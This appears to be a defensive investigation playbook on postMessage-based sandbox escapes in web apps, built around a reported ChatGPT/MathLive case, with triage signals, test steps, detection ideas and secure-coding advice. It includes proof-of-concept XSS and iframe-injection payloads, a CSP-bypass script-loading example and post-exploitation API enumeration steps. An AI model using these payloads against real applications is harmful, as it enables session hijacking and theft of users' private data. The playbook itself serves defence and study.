---
agent: browser
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 70
single_source_claims: 35
uncited_claims: 35
confidence: low
from_proposal: 20261114-095226.json
---

# PostMessage sandbox escape via third-party library handlers

## When this applies
- You're investigating a browser-based web application that uses iframes for sandboxing untrusted content (previews, embeds, user-generated HTML, collaborative documents).
- Suspicious activity originated from an authenticated session but the user claims they only opened a shared link or preview.
- You need to assess sandbox boundaries in a web app that loads third-party libraries (math renderers, chart libraries, rich-text editors, communication widgets) into the main page.
- Session hijacking or data exfiltration occurred without credential theft, extension installation, or malicious downloads.

## Triage signals
**High risk:**
- Third-party library loaded into the main authenticated page exposes a `postMessage` listener (check for `window.addEventListener('message', ...)` or framework-specific message handlers). [09f142bd2640f272-browser]
- The listener processes messages from any origin (`event.origin` not validated, or validated against a loose allowlist). [09f142bd2640f272-browser]
- Message payload is used to manipulate DOM (via `innerHTML`, `outerHTML`, `document.write`, or dynamic element creation). [09f142bd2640f272-browser]
- Application uses Content Security Policy (CSP) with external script-src allowlists (YouTube, Google APIs, CDNs, analytics providers). [09f142bd2640f272-browser]
- Sandboxed iframes and main-page features are both accessible from the same shared resource (e.g., a ChatGPT conversation containing both HTML Preview and interactive graphs). [09f142bd2640f272-browser]

**Medium risk:**
- Third-party library handles keyboard input, clipboard events, or UI customization via postMessage.
- Sandbox uses `sandbox` attribute but does not include `allow-same-origin` or other escape-hatch permissions.
- Application allows user-controlled content rendering (Markdown with HTML, embeds, iframes, SVG uploads).

**Lower risk (but verify):**
- Sandbox and main page are on different domains with strict CSP and no shared libraries.
- All postMessage handlers validate origin and sanitize payloads.
- CSP blocks all external scripts (`script-src 'self'`).

## Investigation path

### 1. Map the sandbox boundary
1. **Identify all sandboxed contexts:** iframes with `sandbox` attribute, separate origins for untrusted content, service workers, etc.
2. **Inventory what runs in the main authenticated page vs. inside the sandbox.** Specifically: which third-party libraries are loaded in each context. [09f142bd2640f272-browser]
3. **Document the trust boundary:** what can the sandbox *not* access directly? (Cookies, localStorage, authenticated APIs, parent DOM.)

### 2. Enumerate postMessage attack surface
1. **List all libraries loaded into the main page.** Use browser DevTools Network tab, view-source, or CSP reports. [09f142bd2640f272-browser]
2. **For each library, search its source for postMessage listeners:**
   - `window.addEventListener('message', ...)`
   - Framework-specific handlers (React `window.postMessage`, Angular message services, etc.)
   - Look in minified/bundled code: search for `"message"` and `event.origin`. [09f142bd2640f272-browser]
3. **Test each handler from the browser console (or from a sandboxed iframe if investigating a real app):**
   ```javascript
   window.postMessage({arbitraryKey: 'testValue'}, '*');
   window.postMessage({html: '<img src=x onerror=alert(1)>'}, '*');
   ```
   - Does the handler validate `event.origin`?
   - What message structure is expected? (Look for documentation or reverse-engineer from code.)
   - Does it touch the DOM with message data? [09f142bd2640f272-browser]

### 3. Test for HTML injection via postMessage
If a handler processes HTML or creates elements:
1. **Construct a payload that injects an iframe without the `sandbox` attribute:**
   ```javascript
   window.postMessage({
     // Adjust keys to match the handler's expected structure
     html: '<iframe src="https://victim.com/"></iframe>'
   }, '*');
   ```
   - If the new iframe inherits the main page's origin, it bypasses the sandbox. [09f142bd2640f272-browser]
2. **Check what the injected iframe can access:** cookies, `fetch()` to authenticated APIs, `parent.document`, `localStorage`. [09f142bd2640f272-browser]

### 4. Test CSP bypass via allowed external scripts
1. **Extract the Content-Security-Policy from response headers.** Look for `script-src` directives. [09f142bd2640f272-browser]
2. **Identify allowed external domains:** `youtube.com`, `googleapis.com`, CDNs, analytics providers. [09f142bd2640f272-browser]
3. **Test if you can load a script from an allowed domain via the HTML injection primitive:**
   ```javascript
   window.postMessage({
     html: '<script src="https://www.youtube.com/malicious.js"></script>'
   }, '*');
   ```
   - YouTube and similar platforms rarely host attacker-controlled JS, but if the injection allows `data:` URLs or if you control a subdomain/path on an allowed origin, CSP is bypassed. [09f142bd2640f272-browser]
   - In the ChatGPT case, the attacker hosted code on YouTube (method not disclosed). [09f142bd2640f272-browser]
4. **Confirm script execution:** does `alert()` or `console.log()` from the external script run in the main page context?

### 5. Map post-exploitation API access
Once code runs in the authenticated session:
1. **Enumerate accessible APIs:** open browser DevTools Network tab, trigger normal app functionality, and note all authenticated endpoints. [09f142bd2640f272-browser]
2. **Test what the injected code can call:** list resources (conversations, documents, files), read sensitive data, perform actions (send messages, transfer funds, change settings). [09f142bd2640f272-browser]
3. **Determine exfiltration paths:** can the code POST data to an external domain, or does CSP `connect-src` block it? (If CSP allows the external script origin, it likely allows connections to it too.) [09f142bd2640f272-browser]

### 6. Trace the attack chain to the entry point
1. **How did the victim reach the malicious resource?** Shared link, email, chat message, support ticket, social media. [09f142bd2640f272-browser]
2. **What user interaction was required?** In the ChatGPT case, the victim opened a shared conversation link; the Preview feature may have auto-loaded or required one click. [09f142bd2640f272-browser]
3. **Was there an external indicator (malicious domain, suspicious sender)?** Shared-link features often appear fully legitimate because the link domain is trusted (e.g., `chatgpt.com/share/...`). [09f142bd2640f272-browser]

## Specific technique: MathLive postMessage keyboard handler (ChatGPT case)
**Context:** MathLive is a math-input library that uses postMessage to communicate with an on-screen keyboard component. When an interactive graph feature in ChatGPT loaded MathLive into the main page, it left a postMessage listener running. [09f142bd2640f272-browser]

**Vulnerability:**
1. MathLive's keyboard message handler accepted messages from any origin (no `event.origin` check). [09f142bd2640f272-browser]
2. The handler allowed raw HTML in the message payload. [09f142bd2640f272-browser]
3. An attacker could send a message from a sandboxed ChatGPT HTML Preview iframe to inject an iframe without a `sandbox` attribute, inheriting the chatgpt.com origin. [09f142bd2640f272-browser]
4. ChatGPT's CSP allowed scripts from `youtube.com`, so the attacker loaded external JS from YouTube to call authenticated APIs and exfiltrate private conversations. [09f142bd2640f272-browser]

**Investigation steps specific to this pattern:**
1. Search for math renderers (MathLive, MathJax, KaTeX), rich-text editors (TinyMCE, CKEditor, Quill), and communication libraries (Socket.io, Pusher) in the main page.
2. Check if the app offers both a sandbox feature (preview, embed) and an interactive/rich-content feature (graphs, math, live collaboration) in the same resource.
3. Test the postMessage handler with:
   ```javascript
   window.postMessage({
     keyboards: '<iframe src="javascript:alert(document.domain)"></iframe>'
   }, '*');
   ```
   (The `keyboards` key was specific to MathLive; adjust to the library's expected structure.)

## Detection ideas
**Browser extension or instrumentation (for security teams with telemetry):**
- Monitor `window.postMessage` calls from sandboxed iframes to the main page, especially when the message contains HTML tags (`<iframe`, `<script`, `<img`, `onerror=`, `javascript:`).
- Alert on new iframes created dynamically in the main page that lack a `sandbox` attribute and have a `src` pointing to the app's own origin.
- Flag CSP violations where a script-src report shows an allowed external domain serving unexpected content.

**Server-side (for web-app defenders):**
- Log authenticated API calls that enumerate all user resources (list all conversations, documents, files) when the session has not previously performed that action.
- Alert on bursts of API reads or data exports in a short time window, especially if they follow a shared-link access.
- Track feature combinations in shared resources: if a single shared item uses both sandbox-required features (HTML preview) and main-page libraries with known message handlers (interactive content), flag for manual review.

**Code review / secure development:**
- **Audit all third-party libraries for postMessage handlers.** Treat any handler that touches the DOM as high-risk.
- **Validate `event.origin` in every message handler:**
  ```javascript
  window.addEventListener('message', (event) => {
    const allowedOrigins = ['https://trusted-domain.com'];
    if (!allowedOrigins.includes(event.origin)) return;
    // ... process event.data
  });
  ```
- **Sanitize message payloads before DOM insertion.** Use DOMPurify or equivalent, and never use `innerHTML` or `outerHTML` with untrusted data.
- **Minimize CSP script-src allowlists.** Remove external domains unless absolutely necessary, and prefer `'nonce-...'` or `'sha256-...'` hashes.
- **Do not load third-party libraries into the main authenticated page if they are only needed inside the sandbox.** Load them in the sandboxed iframe instead.

## Pitfalls
- **A library's documented purpose ("math rendering," "keyboard input") does not bound its security impact.** Any code in the main page can access the full session. [09f142bd2640f272-browser]
- **CSP `script-src` allowlists are effective against inline XSS but not against injection primitives that load external scripts from allowed domains.** Always test external-script loading. [09f142bd2640f272-browser]
- **Sandboxed iframes can still send postMessage to the parent, even when `allow-same-origin` is not set.** The sandbox restricts the iframe's capabilities, not its ability to communicate. [09f142bd2640f272-browser]
- **"Fixed by adding origin checks"** (the ChatGPT remediation) is correct but incomplete. Also validate message structure and sanitize any HTML content. [09f142bd2640f272-browser]
- **Shared-link phishing is high-fidelity because the domain is trusted and the content appears legitimate.** Users and email filters rarely flag these. [09f142bd2640f272-browser]

## Pivots summary
| From | To | Data source | Notes |
|------|----|--------------|---------||
| Sandbox escape report | Third-party libraries in main page | Browser DevTools, view-source, app frontend code | Enumerate all JS loaded outside sandbox |
| Library name (e.g., MathLive) | postMessage handlers | Library source code, GitHub repo, minified bundle search | Search for `addEventListener('message'` |
| postMessage handler | Origin validation logic | JavaScript source, dynamic testing | Test with `window.postMessage(..., '*')` from console |
| HTML injection primitive | CSP script-src allowlist | HTTP response headers (`Content-Security-Policy`) | Identify external domains allowed for scripts |
| CSP-allowed domain | Attacker-controlled content on that domain | Domain functionality, subdomain enumeration, known hosting platforms | E.g., can attacker upload to a CDN allowed by CSP? |
| Injected script execution | Authenticated API surface | Browser DevTools Network tab, app functionality testing | Map what the session can access |
| Shared link access | User interaction required | App UX, feature documentation, incident timeline | Determine phishing plausibility |

## Open questions (from card 09f142bd2640f272)
- Were there any real-world exploitation attempts before the fix, given the 8-day window between disclosure and patch? [09f142bd2640f272-browser]
- What other third-party libraries loaded by ChatGPT or similar AI chat interfaces have unchecked postMessage handlers? [09f142bd2640f272-browser]
- Can similar sandbox-escape chains be constructed in other AI platforms that offer HTML rendering or interactive content features? [09f142bd2640f272-browser]
- How common is the pattern of CSP allowing YouTube as a script source, and can this be abused in other contexts? [09f142bd2640f272-browser]
- What telemetry would OpenAI have to detect post-exploitation API calls that enumerate all conversations or access unusual chat histories? [09f142bd2640f272-browser]

## Sources
- 09f142bd2640f272-browser: https://thehackernews.com/2026/10/a-shared-chatgpt-link-could-run.html
